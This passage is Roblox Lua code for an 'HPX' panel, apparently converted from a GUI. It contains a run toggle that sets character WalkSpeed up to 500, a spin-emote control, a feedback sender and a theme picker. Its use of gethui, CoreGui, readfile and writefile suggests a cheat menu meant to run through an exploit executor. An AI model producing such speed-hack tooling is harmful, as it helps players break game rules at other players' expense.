	local Players = game:GetService('Players')
	local UIS = game:GetService('UserInputService')
	local player = Players.LocalPlayer
	local runButton = script.Parent
	assert(runButton:IsA('GuiButton'), 'O script deve ficar dentro do CmdCorrer (TextButton/ImageButton).')

	local MIN_SPEED, MAX_SPEED, DEFAULT_SPEED = -50, 500, 50
	local BASE_WALK_SPEED = 16
	local velocidade = DEFAULT_SPEED
	local correndo, arrastando = false, false
	local corOriginal, corAtiva = runButton.BackgroundColor3, Color3.fromRGB(0,170,0)
	local conexoes = {}
	local function conectar(signal, fn)
		local c = signal:Connect(fn)
		table.insert(conexoes,c)
		return c
	end

	local mainFrame = runButton:FindFirstAncestor('mainFrame')
	local flyState
	if mainFrame then
		local stalker = mainFrame:FindFirstChild('Jogadores')
		local cmds = stalker and stalker:FindFirstChild('Comandos',true)
		if cmds then
			flyState = cmds:FindFirstChild('FlyAtivo')
			if not flyState then
				flyState = Instance.new('BoolValue')
				flyState.Name = 'FlyAtivo'
				flyState.Parent = cmds
			end
		end
	end

	-- Remove controles antigos criados por versoes anteriores para evitar sobreposicao.
	for _, obj in ipairs(runButton:GetChildren()) do
		if obj.Name == 'HPX_RunLayout' then obj:Destroy() end
	end
	for _, nome in ipairs({'speed','key'}) do
		local antigo = runButton:FindFirstChild(nome)
		if antigo and antigo:IsA('GuiObject') then antigo.Visible = false end
	end
	runButton.Text = ''
	runButton.ClipsDescendants = true
	runButton.AutoButtonColor = false

	local function criar(classe, nome, parent, props)
		local obj = Instance.new(classe)
		obj.Name = nome
		for k,v in pairs(props) do obj[k]=v end
		obj.Parent = parent
		return obj
	end
	local function arredondar(obj, pixels)
		criar('UICorner','Corner',obj,{CornerRadius=UDim.new(pixels >= 100 and .5 or .22,0)})
	end
	local function textoResponsivo(obj, maxSize, minSize)
		obj.TextScaled = true
		criar('UITextSizeConstraint','TextLimit',obj,{MinTextSize=1,MaxTextSize=maxSize})
	end
	local layout = criar('Frame','HPX_RunLayout',runButton,{
		BackgroundTransparency=1,Size=UDim2.fromScale(1,1),Position=UDim2.fromScale(0,0),
		ClipsDescendants=true,Active=false
	})
	local track = criar('Frame','Barra',layout,{
		Position=UDim2.fromScale(.075,.695),Size=UDim2.fromScale(.54,.125),
		BackgroundColor3=Color3.fromRGB(34,43,64),BorderSizePixel=0,Active=true,ZIndex=2
	})
	arredondar(track,100)
	local fill = criar('Frame','Preenchimento',track,{
		Position=UDim2.fromScale(0,0),Size=UDim2.fromScale(0,1),
		BackgroundColor3=Color3.fromRGB(0,170,255),BorderSizePixel=0,ZIndex=3
	})
	arredondar(fill,100)
	local knob = criar('Frame','Bolinha',track,{
		AnchorPoint=Vector2.new(.5,.5),Position=UDim2.fromScale(0,.5),
		Size=UDim2.fromScale(.115,2.0),BackgroundColor3=Color3.fromRGB(245,247,255),
		BorderSizePixel=0,Active=true,ZIndex=4
	})
	criar('UIAspectRatioConstraint','Circular',knob,{AspectRatio=1,AspectType=Enum.AspectType.FitWithinMaxSize})
	arredondar(knob,100)

	local speedBox = criar('TextBox','Valor',layout,{
		Position=UDim2.fromScale(.675,.615),Size=UDim2.fromScale(.27,.285),
		BackgroundColor3=Color3.fromRGB(34,43,64),BorderSizePixel=0,
		Text='50',Font=Enum.Font.GothamBold,TextColor3=Color3.new(1,1,1),
		ClearTextOnFocus=false,TextXAlignment=Enum.TextXAlignment.Center,ZIndex=3
	})
	arredondar(speedBox,8)
	textoResponsivo(speedBox,16,7)

	local function humanoid()
		local char = player.Character
		local h = char and char:FindFirstChildOfClass('Humanoid')
		return h and h.Health > 0 and h or nil
	end
	local function walkSpeed()
		return math.max(0,(velocidade-MIN_SPEED)*BASE_WALK_SPEED/(DEFAULT_SPEED-MIN_SPEED))
	end
	local function atualizarVisual()
		runButton.BackgroundColor3 = correndo and corAtiva or corOriginal
	end
	local function atualizarBarra()
		local p = math.clamp((velocidade-MIN_SPEED)/(MAX_SPEED-MIN_SPEED),0,1)
		fill.Size = UDim2.fromScale(p,1)
		knob.Position = UDim2.fromScale(p,.5)
		if not speedBox:IsFocused() then speedBox.Text = tostring(velocidade) end
	end
	local function definirVelocidade(valor)
		if not valor then return end
		velocidade = math.clamp(math.floor(valor+.5),MIN_SPEED,MAX_SPEED)
		atualizarBarra()
		if correndo then
			local h = humanoid()
			if h then h.WalkSpeed = walkSpeed() end
		end
	end
	local function desligar()
		correndo=false
		local h=humanoid()
		if h then h.WalkSpeed=BASE_WALK_SPEED end
		atualizarVisual()
	end
	local function alternar()
		if correndo then desligar(); return end
		if flyState and flyState.Value then return end
		local h=humanoid()
		if not h then return end
		correndo=true
		h.WalkSpeed=walkSpeed()
		atualizarVisual()
	end

	local numbers = {'Zero','One','Two','Three','Four','Five','Six','Seven','Eight','Nine'}
	conectar(speedBox.FocusLost,function()
		local value=tonumber(speedBox.Text)
		if value then definirVelocidade(value) else atualizarBarra() end
	end)

	local function ajustarPelaTela(x)
		if track.AbsoluteSize.X<=0 then return end
		local p=math.clamp((x-track.AbsolutePosition.X)/track.AbsoluteSize.X,0,1)
		definirVelocidade(MIN_SPEED+(MAX_SPEED-MIN_SPEED)*p)
	end
	for _,gui in ipairs({track,knob}) do
		conectar(gui.InputBegan,function(input)
			if input.UserInputType==Enum.UserInputType.MouseButton1 or input.UserInputType==Enum.UserInputType.Touch then
				arrastando=true
				ajustarPelaTela(input.Position.X)
			end
		end)
	end
	conectar(UIS.InputChanged,function(input)
		if arrastando and (input.UserInputType==Enum.UserInputType.MouseMovement or input.UserInputType==Enum.UserInputType.Touch) then
			ajustarPelaTela(input.Position.X)
		end
	end)
	conectar(UIS.InputEnded,function(input)
		if input.UserInputType==Enum.UserInputType.MouseButton1 or input.UserInputType==Enum.UserInputType.Touch then
			arrastando=false
		end
	end)
	conectar(runButton.Executar.Event,alternar)
	if flyState then
		conectar(flyState:GetPropertyChangedSignal('Value'),function()
			if flyState.Value and correndo then desligar() end
		end)
	end
	conectar(player.CharacterAdded,function()
		if correndo then correndo=false;atualizarVisual() end
	end)
	conectar(script.Destroying,function()
		if correndo then desligar() end
		for _,c in ipairs(conexoes) do c:Disconnect() end
	end)

	atualizarBarra()
	atualizarVisual()
	print('[HPX CORRER] Scale pronto. Atalho e velocidade configuraveis.')

end
local function XSYPHZW_fake_script() -- Fake Script: StarterGui.HPX.mainFrame.Movimento.Ajustes.CmdGirar.AcaoGirar
    local script = Instance.new("LocalScript")
    script.Name = "AcaoGirar"
    script.Parent = Converted["_CmdGirar"]
    local req = require
    local require = function(obj)
        local fake = fake_module_scripts[obj]
        if fake then
            return fake()
        end
        return req(obj)
    end

	-- HPX GIRAR | Visual identico ao Correr, em Scale | LocalScript dentro de GirarButton
	-- Mantem FlyAtivo, atalho exclusivo, speedBox e slider.
	local Players = game:GetService('Players')
	local UIS = game:GetService('UserInputService')
	local player = Players.LocalPlayer
	local girarButton = script.Parent
	assert(girarButton:IsA('GuiButton'), 'O script deve ficar dentro do CmdGirar (TextButton/ImageButton).')



	local MIN_SPEED, MAX_SPEED, DEFAULT_SPEED = 50, 500, 50
	-- O ID 109911619869564 e um ITEM de catalogo do tipo EmoteAnimation.
	-- Nao funciona diretamente com Animator:LoadAnimation().
	-- Use o emote Spin equipado no avatar, ou informe abaixo um ID de CLIP valido.
	local CLIP_ANIMACAO_ID = ""  -- exemplo: "rbxassetid://SEU_ID_DE_ANIMACAO"
	local NOME_EMOTE_EQUIPADO = "Spin"
	local EMOTE_CATALOGO_ID = 109911619869564
	local velocidade = DEFAULT_SPEED
	local function velocidadeAnimacao() return velocidade / DEFAULT_SPEED end
	local girando, arrastando = false, false
	local trackAnimacao = nil
	local corOriginal, corAtiva = girarButton.BackgroundColor3, Color3.fromRGB(0,170,0)
	local conexoes = {}
	local function conectar(signal, fn)
		local c = signal:Connect(fn)
		table.insert(conexoes,c)
		return c
	end

	local mainFrame = girarButton:FindFirstAncestor('mainFrame')
	local flyState
	if mainFrame then
		local stalker = mainFrame:FindFirstChild('Jogadores')
		local cmds = stalker and stalker:FindFirstChild('Comandos',true)
		if cmds then
			flyState = cmds:FindFirstChild('FlyAtivo')
			if not flyState then
				flyState = Instance.new('BoolValue')
				flyState.Name = 'FlyAtivo'
				flyState.Parent = cmds
			end
		end
	end

	-- Remove controles antigos criados por versoes anteriores para evitar sobreposicao.
	for _, obj in ipairs(girarButton:GetChildren()) do
		if obj.Name == 'HPX_GirarLayout' or obj.Name:match('^HPX_Girar') then obj:Destroy() end
	end
	for _, nome in ipairs({'speed','key'}) do
		local antigo = girarButton:FindFirstChild(nome)
		if antigo and antigo:IsA('GuiObject') then antigo.Visible = false end
	end
	girarButton.Text = ''
	girarButton.ClipsDescendants = true
	girarButton.AutoButtonColor = false

	local function criar(classe, nome, parent, props)
		local obj = Instance.new(classe)
		obj.Name = nome
		for k,v in pairs(props) do obj[k]=v end
		obj.Parent = parent
		return obj
	end
	local function arredondar(obj, pixels)
		criar('UICorner','Corner',obj,{CornerRadius=UDim.new(pixels >= 100 and .5 or .22,0)})
	end
	local function textoResponsivo(obj, maxSize, minSize)
		obj.TextScaled = true
		criar('UITextSizeConstraint','TextLimit',obj,{MinTextSize=1,MaxTextSize=maxSize})
	end
	local layout = criar('Frame','HPX_GirarLayout',girarButton,{
		BackgroundTransparency=1,Size=UDim2.fromScale(1,1),Position=UDim2.fromScale(0,0),
		ClipsDescendants=true,Active=false
	})
	local track = criar('Frame','Barra',layout,{
		Position=UDim2.fromScale(.075,.695),Size=UDim2.fromScale(.54,.125),
		BackgroundColor3=Color3.fromRGB(34,43,64),BorderSizePixel=0,Active=true,ZIndex=2
	})
	arredondar(track,100)
	local fill = criar('Frame','Preenchimento',track,{
		Position=UDim2.fromScale(0,0),Size=UDim2.fromScale(0,1),
		BackgroundColor3=Color3.fromRGB(0,170,255),BorderSizePixel=0,ZIndex=3
	})
	arredondar(fill,100)
	local knob = criar('Frame','Bolinha',track,{
		AnchorPoint=Vector2.new(.5,.5),Position=UDim2.fromScale(0,.5),
		Size=UDim2.fromScale(.115,2.0),BackgroundColor3=Color3.fromRGB(245,247,255),
		BorderSizePixel=0,Active=true,ZIndex=4
	})
	criar('UIAspectRatioConstraint','Circular',knob,{AspectRatio=1,AspectType=Enum.AspectType.FitWithinMaxSize})
	arredondar(knob,100)

	local speedBox = criar('TextBox','Valor',layout,{
		Position=UDim2.fromScale(.675,.615),Size=UDim2.fromScale(.27,.285),
		BackgroundColor3=Color3.fromRGB(34,43,64),BorderSizePixel=0,
		Text='50',Font=Enum.Font.GothamBold,TextColor3=Color3.new(1,1,1),
		ClearTextOnFocus=false,TextXAlignment=Enum.TextXAlignment.Center,ZIndex=3
	})
	arredondar(speedBox,8)
	textoResponsivo(speedBox,16,7)

	local function humanoid()
		local char = player.Character
		local h = char and char:FindFirstChildOfClass('Humanoid')
		return h and h.Health > 0 and h or nil
	end
	local function atualizarVisual()
		girarButton.BackgroundColor3 = girando and corAtiva or corOriginal
	end
	local function atualizarBarra()
		local p = math.clamp((velocidade-MIN_SPEED)/(MAX_SPEED-MIN_SPEED),0,1)
		fill.Size = UDim2.fromScale(p,1)
		knob.Position = UDim2.fromScale(p,.5)
		if not speedBox:IsFocused() then speedBox.Text = tostring(velocidade) end
	end
	local function definirVelocidade(valor)
		if not valor then return end
		velocidade = math.clamp(math.floor(valor+.5),MIN_SPEED,MAX_SPEED)
		atualizarBarra()
		if trackAnimacao and trackAnimacao.IsPlaying then
			trackAnimacao:AdjustSpeed(velocidadeAnimacao())
		end
	end
	local function desligar()
		girando=false
		if trackAnimacao then
			pcall(function() trackAnimacao:Stop(.12) end)
			trackAnimacao = nil
		end
		atualizarVisual()
	end
	local function iniciarAnimacao(h)
		local animator = h:FindFirstChildOfClass('Animator')
		if not animator then
			warn('[HPX GIRAR] Animator nao encontrado no Humanoid.')
			return nil
		end
		if CLIP_ANIMACAO_ID ~= '' then
			local anim = Instance.new('Animation')
			anim.AnimationId = CLIP_ANIMACAO_ID
			local ok, result = pcall(function() return animator:LoadAnimation(anim) end)
			anim:Destroy()
			if not ok then
				warn('[HPX GIRAR] Falha ao carregar clip:', result)
				return nil
			end
			result.Looped = true
			result.Priority = Enum.AnimationPriority.Action
			result:Play(.1,1,velocidadeAnimacao())
			return result
		end
		-- O asset e um emote de catalogo, e nao um AnimationId.
		-- Tenta registra-lo no HumanoidDescription ANTES de tocar.
		-- A plataforma ainda pode exigir posse/permissao e permissao do jogo.
		local descricao = h:FindFirstChildOfClass('HumanoidDescription')
		if descricao then
			local jaExiste = false
			local okLista, emotes = pcall(function() return descricao:GetEmotes() end)
			if okLista and type(emotes) == 'table' then
				for _, ids in pairs(emotes) do
					for _, id in ipairs(ids) do
						if tonumber(id) == EMOTE_CATALOGO_ID then jaExiste = true end
					end
				end
			end
			if not jaExiste then
				local okAdicionar, erroAdicionar = pcall(function()
					descricao:AddEmote(NOME_EMOTE_EQUIPADO, EMOTE_CATALOGO_ID)
				end)
				if not okAdicionar then
					warn('[HPX GIRAR] Nao foi possivel registrar o emote:', erroAdicionar)
				end
			end
			local okEquipados, equipados = pcall(function() return descricao:GetEquippedEmotes() end)
			if okEquipados then
				local nomes, achou = {}, false
				for _, info in ipairs(equipados) do
					local nome = typeof(info)=='table' and info.Name or info
					if type(nome)=='string' then
						table.insert(nomes,nome)
						if nome==NOME_EMOTE_EQUIPADO then achou=true end
					end
				end
				if not achou then
					if #nomes >= 8 then table.remove(nomes,8) end
					table.insert(nomes,NOME_EMOTE_EQUIPADO)
					pcall(function() descricao:SetEquippedEmotes(nomes) end)
				end
			end
		else
			warn('[HPX GIRAR] HumanoidDescription nao encontrado. Equipe Spin no avatar.')
		end
		local antes = {}
		for _, track in ipairs(animator:GetPlayingAnimationTracks()) do antes[track] = true end
		local ok, err = pcall(function() h:PlayEmoteAsync(NOME_EMOTE_EQUIPADO) end)
		if not ok then
			warn('[HPX GIRAR] Spin indisponivel neste personagem. O Roblox pode exigir emote adquirido/equipado ou impedir alteracoes locais:', err)
			return nil
		end
		for tentativa=1,12 do
			for _, track in ipairs(animator:GetPlayingAnimationTracks()) do
				if not antes[track] and track.IsPlaying then
					track.Looped = true
					track:AdjustSpeed(velocidadeAnimacao())
					return track
				end
			end
			task.wait(.05)
		end
		warn('[HPX GIRAR] Emote acionado, mas nao foi possivel identificar a faixa para mudar sua velocidade.')
		return nil
	end
	local inicializando = false
	local function alternar()
		if girando then desligar(); return end
		if inicializando or (flyState and flyState.Value) then return end
		local h=humanoid()
		if not h then return end
		inicializando = true
		local track = iniciarAnimacao(h)
		inicializando = false
		if not track then return end
		trackAnimacao=track
		girando=true
		atualizarVisual()
		local atual = track
		conectar(track.Stopped,function()
			if trackAnimacao == atual then
				trackAnimacao=nil
				girando=false
				atualizarVisual()
			end
		end)
	end

	local numbers = {'Zero','One','Two','Three','Four','Five','Six','Seven','Eight','Nine'}
	conectar(speedBox.FocusLost,function()
		local value=tonumber(speedBox.Text)
		if value then definirVelocidade(value) else atualizarBarra() end
	end)

	local function ajustarPelaTela(x)
		if track.AbsoluteSize.X<=0 then return end
		local p=math.clamp((x-track.AbsolutePosition.X)/track.AbsoluteSize.X,0,1)
		definirVelocidade(MIN_SPEED+(MAX_SPEED-MIN_SPEED)*p)
	end
	for _,gui in ipairs({track,knob}) do
		conectar(gui.InputBegan,function(input)
			if input.UserInputType==Enum.UserInputType.MouseButton1 or input.UserInputType==Enum.UserInputType.Touch then
				arrastando=true
				ajustarPelaTela(input.Position.X)
			end
		end)
	end
	conectar(UIS.InputChanged,function(input)
		if arrastando and (input.UserInputType==Enum.UserInputType.MouseMovement or input.UserInputType==Enum.UserInputType.Touch) then
			ajustarPelaTela(input.Position.X)
		end
	end)
	conectar(UIS.InputEnded,function(input)
		if input.UserInputType==Enum.UserInputType.MouseButton1 or input.UserInputType==Enum.UserInputType.Touch then
			arrastando=false
		end
	end)
	conectar(girarButton.Executar.Event,alternar)
	if flyState then
		conectar(flyState:GetPropertyChangedSignal('Value'),function()
			if flyState.Value and girando then desligar() end
		end)
	end
	conectar(player.CharacterAdded,function()
		if girando then girando=false;atualizarVisual() end
	end)
	conectar(script.Destroying,function()
		if girando then desligar() end
		for _,c in ipairs(conexoes) do c:Disconnect() end
	end)

	atualizarBarra()
	atualizarVisual()
	print('[HPX GIRAR] Pronto. Tentativa de registrar Spin no HumanoidDescription ativa.')

end
local function IMMNFY_fake_script() -- Fake Script: StarterGui.HPX.mainFrame.feedbackFrame.EnviarFeedback
    local script = Instance.new("LocalScript")
    script.Name = "EnviarFeedback"
    script.Parent = Converted["_feedbackFrame"]
    local req = require
    local require = function(obj)
        local fake = fake_module_scripts[obj]
        if fake then
            return fake()
        end
        return req(obj)
    end

	-- LocalScript dentro de mainFrame > feedbackFrame.
	-- Usa a conexão do chat local para enviar o feedback ao site HPX.

	local frame = script.Parent
	local mainFrame = frame:FindFirstAncestor("mainFrame") or frame.Parent
	local players = game:GetService("Players")
	local player = players.LocalPlayer
	local input = frame:WaitForChild("escrita", 10)
	local button = frame:WaitForChild("EnviarFeed", 10)
	if not input or not input:IsA("TextBox") or not button or not button:IsA("GuiButton") then
		warn("[HPX Feedback] O feedbackFrame precisa do TextBox escrita e de um botao EnviarFeed.")
		return
	end

	input.ClearTextOnFocus = false
	input.MultiLine = true
	input.PlaceholderText = "Escreva uma mensagem para a equipe do HPX"

	local label = button:IsA("TextButton") and button or button:FindFirstChildWhichIsA("TextLabel", true)
	local originalText = label and label.Text or "Enviar"
	local sending = false
	local statusVersion = 0

	local function setButtonText(text: string)
		if label and label.Parent then
			label.Text = text
		end
	end

	local function showStatus(text: string)
		statusVersion += 1
		local version = statusVersion
		setButtonText(text)
		task.delay(3, function()
			if button.Parent and statusVersion == version then
				setButtonText(originalText)
			end
		end)
	end

	local function findSubmit()
		local roots = { frame, mainFrame }
		local playerGui = player and player:FindFirstChildOfClass("PlayerGui")
		if playerGui then table.insert(roots, playerGui) end

		for _, root in ipairs(roots) do
			if root then
				local candidate = root:FindFirstChild("HPXEnviarFeedback", true)
				if candidate and candidate:IsA("BindableFunction") then
					return candidate
				end
			end
		end
		return nil
	end

	button.Activated:Connect(function()
		if sending then return end

		local draft = input.Text
		local message = draft:match("^%s*(.-)%s*$") or ""
		local length = utf8.len(message)
		if message == "" then
			showStatus("Digite uma mensagem")
			return
		end
		if not length or length > 1000 then
			showStatus("Limite de 1000 caracteres")
			return
		end

		local submit = findSubmit()
		local deadline = os.clock() + 10
		while not submit and os.clock() < deadline do
			task.wait(0.1)
			submit = findSubmit()
		end
		if not submit or not submit:IsA("BindableFunction") then
			showStatus("Chat indisponivel")
			return
		end

		sending = true
		statusVersion += 1
		setButtonText("Enviando...")
		button.Active = false
		local called, ok, status = pcall(function()
			return submit:Invoke(message)
		end)
		sending = false
		button.Active = true
		if not button.Parent then return end

		if called and ok == true then
			if input.Text == draft then input.Text = "" end
			showStatus("Enviado!")
		else
			showStatus(called and type(status) == "string" and status or "Falha no envio")
		end
	end)

end
local function LUUDHTA_fake_script() -- Fake Script: StarterGui.HPX.mainFrame.Temas.framestema.AplicarTemas
    local script = Instance.new("LocalScript")
    script.Name = "AplicarTemas"
    script.Parent = Converted["_framestema"]
    local req = require
    local require = function(obj)
        local fake = fake_module_scripts[obj]
        if fake then
            return fake()
        end
        return req(obj)
    end

	--drtus dev
	local Players = game:GetService("Players")
	local RunService = game:GetService("RunService")
	local ContentProvider = game:GetService("ContentProvider")
	local player = Players.LocalPlayer
	if not player then return end
	local function findMain()
		local node = script and script.Parent
		while node do
			if node.Name == "mainFrame" and node:IsA("GuiObject") then return node end
			node = node.Parent
		end
		local roots = {player:FindFirstChildOfClass("PlayerGui")}
		pcall(function()
			if type(gethui) == "function" then table.insert(roots, gethui()) end
		end)
		pcall(function() table.insert(roots, game:GetService("CoreGui")) end)
		for _, root in ipairs(roots) do
			local found = root:FindFirstChild("mainFrame", true)
			if found and found:IsA("GuiObject") then return found end
		end
		return nil
	end
	local mainFrame
	for _ = 1, 40 do
		mainFrame = findMain()
		if mainFrame then break end
		task.wait(0.5)
	end
	if not mainFrame then
		warn("[HPX] mainFrame nÃ£o encontrado.")
		return
	end
	local temas = mainFrame:WaitForChild("Temas", 10)
	if not temas or not temas:IsA("GuiObject") then return end
	local host = temas:FindFirstChild("framestema") or temas:FindFirstChild("Frame")
	if host and not host:IsA("GuiObject") then return end
	if not host then
		host = Instance.new("Frame")
		host.Name = "framestema"
		host.Size = UDim2.fromScale(1, 1)
		host.BackgroundTransparency = 1
		host.Parent = temas
	end

	local previous = mainFrame:FindFirstChild("HPXThemeController")
	if previous and previous:IsA("BindableFunction") then
		pcall(function() previous:Invoke("Shutdown") end)
	end

	local hpxLabel = mainFrame:FindFirstChild("hpx", true)
		or mainFrame:FindFirstChild("HPX", true)
		or mainFrame:FindFirstChild("Hpx", true)
	if hpxLabel and not (hpxLabel:IsA("TextLabel") or hpxLabel:IsA("TextButton") or hpxLabel:IsA("TextBox")) then
		hpxLabel = nil
	end
	local originalLogo = hpxLabel and {
		TextColor3 = hpxLabel.TextColor3,
		TextStrokeColor3 = hpxLabel.TextStrokeColor3,
		TextStrokeTransparency = hpxLabel.TextStrokeTransparency,
	}

	local rgb = Color3.fromRGB
	local white = rgb(255, 255, 255)
	local originalColor = mainFrame.BackgroundColor3
	local originalGradients = {}
	for _, child in ipairs(mainFrame:GetChildren()) do
		if child:IsA("UIGradient") then originalGradients[child] = child.Enabled end
	end

	local ASSETS = {
		heart = {id = "10723406885", fallback = "rbxasset://textures/ui/Moments/Reactions/heart-large@3x.png"},
		tree = {id = "10747362748"},
		star = {id = "10734966248"},
		snowflake = {id = "10734964600"},
		check = {id = "10709790644"},
		sparkle = {uri = "rbxasset://textures/sparkle.png"},
		halo = {uri = "rbxasset://textures/particles/smoke_main.dds"},
		dot = {uri = "rbxasset://textures/whiteCircle.png"},
	}
	for _, asset in pairs(ASSETS) do
		if asset.id then
			asset.uri = "rbxassetid://" .. asset.id
			asset.thumbnail = "rbxthumb://type=Asset&id=" .. asset.id .. "&w=150&h=150"
		end
		asset.targets = setmetatable({}, {__mode = "k"})
	end

	local themes = {
		{id = "galaxia", name = "Galaxy", detail = "Estrelas e nebulosas", icon = "star", a = rgb(16, 20, 61), b = rgb(71, 37, 140), ink = rgb(181, 138, 255), effect = "stars", amount = 0},
		{id = "namorados", name = "Love", detail = "Corações animados", icon = "heart", a = rgb(20, 3, 20), b = rgb(115, 12, 65), ink = rgb(255, 100, 165), effect = "hearts", amount = 0},
		{id = "natal", name = "Natal", detail = "Neve e luzes", icon = "tree", a = rgb(5, 34, 29), b = rgb(22, 94, 62), ink = rgb(255, 211, 132), effect = "snow", amount = 24},
		{id = "gelo", name = "Ice", detail = "Flocos e cristais", icon = "snowflake", a = rgb(10, 28, 54), b = rgb(39, 91, 130), ink = rgb(174, 230, 255), effect = "ice", amount = 20},
	}
	local colors = {
		{id = "azul", name = "Azul", color = rgb(42, 99, 224)},
		{id = "vermelho", name = "Vermelho", color = rgb(211, 57, 76)},
		{id = "rosa", name = "Rosa", color = rgb(215, 66, 151)},
		{id = "roxo", name = "Roxo", color = rgb(132, 71, 218)},
		{id = "laranja", name = "Laranja", color = rgb(230, 119, 43)},
		{id = "amarelo", name = "Amarelo", color = rgb(225, 181, 43)},
		{id = "verde", name = "Verde", color = rgb(42, 155, 91)},
		{id = "turquesa", name = "Turquesa", color = rgb(33, 162, 147)},
		{id = "ciano", name = "Ciano", color = rgb(36, 157, 206)},
		{id = "cinza", name = "Cinza", color = rgb(92, 107, 131)},
	}
	local catalog = {original = {id = "original", name = "Original", a = originalColor, b = originalColor}}
	for _, theme in ipairs(themes) do catalog[theme.id] = theme end
	for _, entry in ipairs(colors) do
		catalog[entry.id] = {id = entry.id, name = entry.name, a = entry.color, b = entry.color}
		local pastel = entry.color:Lerp(rgb(255, 247, 243), 0.65)
		local id = entry.id .. "-pastel"
		catalog[id] = {id = id, name = entry.name .. " pastel", a = pastel, b = pastel}
	end

	local THEME_FILE = "HPX_theme.txt"
	local function loadSavedTheme()
		if type(readfile) ~= "function" then return nil end
		if type(isfile) == "function" then
			local ok, exists = pcall(isfile, THEME_FILE)
			if ok and not exists then return nil end
		end
		local ok, value = pcall(readfile, THEME_FILE)
		if not ok or type(value) ~= "string" then return nil end
		return string.match(value, "^%s*(.-)%s*$")
	end

	local function saveTheme(id)
		mainFrame:SetAttribute("HPXThemeId", id)
		if type(writefile) == "function" then
			local ok, err = pcall(writefile, THEME_FILE, id)
			if not ok then warn("[HPX] Nao foi possivel salvar o tema: " .. tostring(err)) end
		end
	end

	local alive = true
	local connections, owned, buttons, grids = {}, {}, {}, {}
	local particles, bulbs, obstacles, bursts = {}, {}, {}, {}
	local decorations = {}
	local galaxyScene, galaxyBaseGradient, galaxyBorderGlow, galaxyBorderGradient
	local galaxyNebulas, galaxyStars, galaxyMeteors = {}, {}, {}
	local motion = mainFrame:GetAttribute("HPXThemeMotion") ~= false
	local current = "original"
	local clock, accumulator = 0, 0
	local renderer, effects, rim, rimGradient, border, transition
	local nightScene, nightMoon, nightMoonGlow
	local nightStars, nightClouds, nightMeteors = {}, {}, {}
	local liveA, liveB = originalColor, originalColor
	local random = Random.new()
	local z = math.max(host.ZIndex + 1, 12)

	local function connect(signal, callback)
		local connection = signal:Connect(callback)
		table.insert(connections, connection)
		return connection
	end

	local function make(className, properties, parent)
		local object = Instance.new(className)
		if object:IsA("GuiObject") then
			object.BorderSizePixel = 0
			object.ZIndex = z
			object.Active = object:IsA("GuiButton")
			object.Selectable = object:IsA("GuiButton")
		end
		for key, value in pairs(properties) do object[key] = value end
		object.Parent = parent
		return object
	end

	local function sendLayerBehindPanel(layer)
		if not layer then return end
		if layer:IsA("GuiObject") then layer.ZIndex = 0 end
	end

	local function round(parent, radius)
		return make("UICorner", {CornerRadius = UDim.new(0, radius)}, parent)
	end

	local function assetImage(key, parent, properties)
		local asset = ASSETS[key]
		local image = make("ImageLabel", {
			BackgroundTransparency = 1, Image = asset.uri, ImageColor3 = white,
			ScaleType = Enum.ScaleType.Fit, Size = UDim2.fromScale(1, 1),
		}, parent)
		for property, value in pairs(properties or {}) do image[property] = value end
		asset.targets[image] = true
		return image
	end

	local function useAsset(asset, uri)
		if not alive then return end
		asset.uri = uri
		for image in pairs(asset.targets) do
			if image.Parent then image.Image = uri end
		end
	end

	local function loadAsset(asset)
		local function preload(uri)
			local loaded = false
			local ok = pcall(function()
				ContentProvider:PreloadAsync({uri}, function(_, status)
					loaded = status == Enum.AssetFetchStatus.Success
				end)
			end)
			return ok and loaded
		end
		if preload(asset.uri) or not alive then return end
		if asset.thumbnail and preload(asset.thumbnail) then
			useAsset(asset, asset.thumbnail)
		elseif alive then
			useAsset(asset, asset.fallback or ASSETS.sparkle.uri)
		end
	end

	local function scaleText(object, limit)
		object.TextScaled = true
		object.TextWrapped = true
		make("UITextSizeConstraint", {MinTextSize = 1, MaxTextSize = limit}, object)
		return object
	end

	local function label(parent, text, position, size, textSize, color)
		return scaleText(make("TextLabel", {
			BackgroundTransparency = 1, Text = text, Position = position, Size = size,
			Font = Enum.Font.GothamMedium, TextColor3 = color or rgb(236, 240, 255),
			TextXAlignment = Enum.TextXAlignment.Left, TextYAlignment = Enum.TextYAlignment.Center,
		}, parent), textSize)
	end

	local function own(object)
		object:SetAttribute("HPXThemeOwned", true)
		table.insert(owned, object)
		return object
	end

	local gradient = own(make("UIGradient", {Name = "HPXThemeGradient", Enabled = false}, mainFrame))
	local controller = own(make("BindableFunction", {Name = "HPXThemeController"}, mainFrame))
	local logoGradient, logoStroke
	if hpxLabel then
		logoGradient = own(make("UIGradient", {
			Name = "HPXThemeLogoGradient", Enabled = false, Rotation = 25,
		}, hpxLabel))
		logoStroke = own(make("UIStroke", {
			Name = "HPXThemeLogoStroke", Enabled = false, Thickness = 1.2, Transparency = 0.25,
		}, hpxLabel))
	end
	local root = own(make("Frame", {
		Name = "HPXThemePicker", Size = UDim2.fromScale(1, 1),
		BackgroundColor3 = rgb(14, 18, 29), ClipsDescendants = true,
	}, host))
	round(root, 10)
	local originalRootTransparency = root.BackgroundTransparency

	local title = label(root, "Seu painel, seu estilo", UDim2.fromScale(.035, .024), UDim2.fromScale(.65, .074), 19)
	title.Font = Enum.Font.GothamBold
	local activeLabel = label(root, "Original", UDim2.fromScale(.035, .108), UDim2.fromScale(.93, .058), 14, rgb(162, 175, 204))

	local reset = make("TextButton", {
		Name = "Original", Text = "Restaurar", Font = Enum.Font.GothamBold, TextSize = 11,
		TextColor3 = rgb(213, 223, 246), BackgroundColor3 = rgb(37, 46, 66),
		Position = UDim2.fromScale(.735, .027), Size = UDim2.fromScale(.23, .093), AutoButtonColor = true,
	}, root)
	scaleText(reset, 13)
	make("UIPadding", {PaddingLeft=UDim.new(.07,0), PaddingRight=UDim.new(.07,0)}, reset)
	round(reset, 8)

	local motionButton = make("TextButton", {
		Name = "Animacoes", Text = "", AutoButtonColor = false,
		Position = UDim2.fromScale(.035, .19), Size = UDim2.fromScale(.93, .103),
		BackgroundColor3 = rgb(24, 32, 48),
	}, root)
	round(motionButton, 9)
	label(motionButton, "Efeitos animados", UDim2.fromScale(.03, .19), UDim2.fromScale(.62, .62), 14)
	local toggleLabel = label(motionButton, "", UDim2.fromScale(.67, .22), UDim2.fromScale(.30, .56), 13)
	toggleLabel.TextXAlignment = Enum.TextXAlignment.Right

	local list = make("ScrollingFrame", {
		Name = "Opcoes", Position = UDim2.fromScale(.025, .32), Size = UDim2.fromScale(.95, .655),
		BackgroundTransparency = 1, CanvasSize = UDim2.new(), AutomaticCanvasSize = Enum.AutomaticSize.None,
		ScrollBarThickness = 3, ScrollBarImageColor3 = rgb(100, 118, 160),
